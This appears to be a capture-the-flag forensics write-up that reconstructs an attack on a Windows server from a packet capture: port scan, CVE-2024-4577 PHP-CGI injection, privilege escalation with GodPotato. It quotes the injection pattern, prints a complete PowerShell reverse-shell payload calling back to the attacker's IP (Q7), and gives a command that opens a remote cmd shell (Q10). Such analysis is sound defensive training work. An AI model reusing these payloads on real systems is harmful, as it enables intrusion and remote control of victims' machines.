# Operation Crypto Trace

**Q1:** `192.168.170.128`

![](../assets/rtr_408c3d33de.png)

Looking at the endpoints, the local network has only 2 hosts: `192.168.170.130` and `192.168.170.128`. I tried both. The second one was accepted, so `192.168.170.130` is the victim server.

**Q2:** `8`

After I knew the attacker and the victim, I filtered the connections from the attacker to the victim.

![](../assets/rtr_6cda154621.png)

The attacker ran a SYN scan on many ports. To find the open ports, I looked for SYN-ACK replies from the victim.

![](../assets/rtr_3ca2ae015e.png)

The victim replied on 8 ports: `22`, `443`, `445`, `3389`, `139`, `80`, `135`, `5357`.

**Q3:** `22`

The first open port is port 22, as shown in the Q2 image.

**Q4:** `CVE-2024-4577`

I saw a suspicious POST scan from the attacker to the victim.

![](../assets/rtr_3338572909.png)

The pattern `%ADd`, `allow_url_include=1`, and `auto_prepend_file=php://input` points to a PHP-CGI argument injection:

![](../assets/rtr_4c5aa3e7dc.png)

**Q5:** `PHP 8.1.25`

From that POST frame, I followed the HTTP stream and got the version of the vulnerable product.

![](../assets/rtr_b039ae9089.png)

**Q6:** `cristo`

The response after `whoami` in the Q5 image shows `desktop-htvplb2\cristo`.

**Q7:** `2025-01-22 16:47:32`

In POST packet 6, the attacker sent a reverse shell payload:

```php
<?php system('powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient(\'192.168.170.128\',4545);$stream = $client.GetStream();[byte[]] $buffer = 0..65535|%{0};while(($i = $stream.Read($buffer, 0, $buffer.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \'PS \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"'); ?>
```

![](../assets/rtr_736993132c.png)

**Q8:** `T1190`

This is chained from CVE-2024-4577.

![](../assets/rtr_75381f9396.png)

**Q9:** `GodPotato-NET4.exe`

![](../assets/rtr_03715f939e.png)

I followed the TCP stream of the reverse shell, then moved to the next stream. The attacker ran several commands after getting access. One of them installed `GodPotato-NET4.exe` for privilege escalation.

**Q10:** `./TimeProvider.exe -cmd "time.exe 192.168.170.128 5555 -e cmd"`

The Q9 image shows the attacker running this command on that malicious file.

**Q11:** `Cannot create process Win32Error:2`

![](../assets/rtr_464f517674.png)

Running that command failed. The error code is attached.
